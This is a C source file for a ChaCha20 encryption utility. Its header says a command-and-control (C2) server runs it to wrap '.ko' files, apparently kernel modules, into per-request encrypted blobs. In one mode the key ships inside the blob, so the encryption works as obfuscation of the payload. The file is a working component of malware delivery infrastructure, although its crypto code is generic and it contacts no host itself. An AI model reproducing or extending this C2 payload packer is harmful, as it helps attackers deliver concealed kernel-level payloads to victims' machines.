/* chacha_tool.c — encrypt/decrypt side of the shared impl.
 * Used by the C2 server (via subprocess) to produce per-request blobs.
 *
 *   enc:           chacha_tool enc           <in.ko >out.blob  (random key+nonce; key IN blob)
 *   enc with key:  chacha_tool enc <hexkey>  <in.ko >out.blob  (nonce only; key NOT in blob)
 *   dec:           chacha_tool dec           <in.blob >out.ko  (key from blob)
 *   dec with key:  chacha_tool dec <hexkey>  <in.blob >out.ko  (key from arg, blob has no key)
 *
 * Blob layout (no key arg): [32B key][12B nonce][ciphertext]
 * Blob layout (key arg):    [12B nonce][ciphertext]
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>

void chacha20_xor(uint8_t *buf, size_t len,
                  const uint8_t key[32], const uint8_t nonce[12],
                  uint32_t counter);

static uint8_t *read_all(size_t *n)
{
    size_t cap = 1 << 20, len = 0;
    uint8_t *buf = malloc(cap);
    ssize_t r;
    while ((r = read(0, buf + len, cap - len)) > 0) {
        len += (size_t)r;
        if (len == cap) {
            cap *= 2;
            uint8_t *nb = realloc(buf, cap);
            if (!nb) { perror("realloc"); exit(1); }
            buf = nb;
        }
    }
    *n = len;
    return buf;
}

/* Parse 64-char hex string into 32-byte key. Returns 0 on success. */
static int hex_to_key(const char *hex, uint8_t key[32])
{
    if (strlen(hex) != 64) return -1;
    for (int i = 0; i < 32; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        key[i] = (uint8_t)b;
    }
    return 0;
}

int main(int argc, char **argv)
{
    if (argc < 2) {
        fprintf(stderr, "usage: %s enc|dec\n", argv[0]);
        return 1;
    }

    if (strcmp(argv[1], "enc") == 0) {
        size_t n;
        uint8_t *data = read_all(&n);
        uint8_t key[32], nonce[12];
        int external_key = (argc >= 3);

        int ufd = open("/dev/urandom", O_RDONLY);
        if (ufd < 0) { perror("urandom"); return 1; }

        if (external_key) {
            if (hex_to_key(argv[2], key) != 0) {
                fprintf(stderr, "bad hex key (need 64 hex chars)\n");
                return 1;
            }
            if (read(ufd, nonce, 12) != 12) {
                perror("read urandom"); return 1;
            }
        } else {
            if (read(ufd, key, 32) != 32 || read(ufd, nonce, 12) != 12) {
                perror("read urandom"); return 1;
            }
        }
        close(ufd);

        chacha20_xor(data, n, key, nonce, 1);

        /* When key is external, omit it — caller already has it */
        if (!external_key) {
            if (write(1, key, 32) != 32) return 1;
        }
        if (write(1, nonce, 12) != 12) return 1;
        size_t off = 0;
        while (off < n) {
            ssize_t w = write(1, data + off, n - off);
            if (w <= 0) return 1;
            off += (size_t)w;
        }
        return 0;
    }

    if (strcmp(argv[1], "dec") == 0) {
        size_t n;
        uint8_t *blob = read_all(&n);
        int external_key = (argc >= 3);
        uint8_t ext_key[32];
        uint8_t *key, *nonce, *ct;
        size_t ct_len;

        if (external_key) {
            if (hex_to_key(argv[2], ext_key) != 0) {
                fprintf(stderr, "bad hex key (need 64 hex chars)\n");
                return 1;
            }
            if (n < 12) { fprintf(stderr, "blob too short\n"); return 1; }
            key = ext_key;
            nonce = blob;
            ct = blob + 12;
            ct_len = n - 12;
        } else {
            if (n < 44) { fprintf(stderr, "blob too short\n"); return 1; }
            key = blob;
            nonce = blob + 32;
            ct = blob + 44;
            ct_len = n - 44;
        }

        chacha20_xor(ct, ct_len, key, nonce, 1);
        size_t off = 0;
        while (off < ct_len) {
            ssize_t w = write(1, ct + off, ct_len - off);
            if (w <= 0) return 1;
            off += (size_t)w;
        }
        return 0;
    }

    return 1;
}
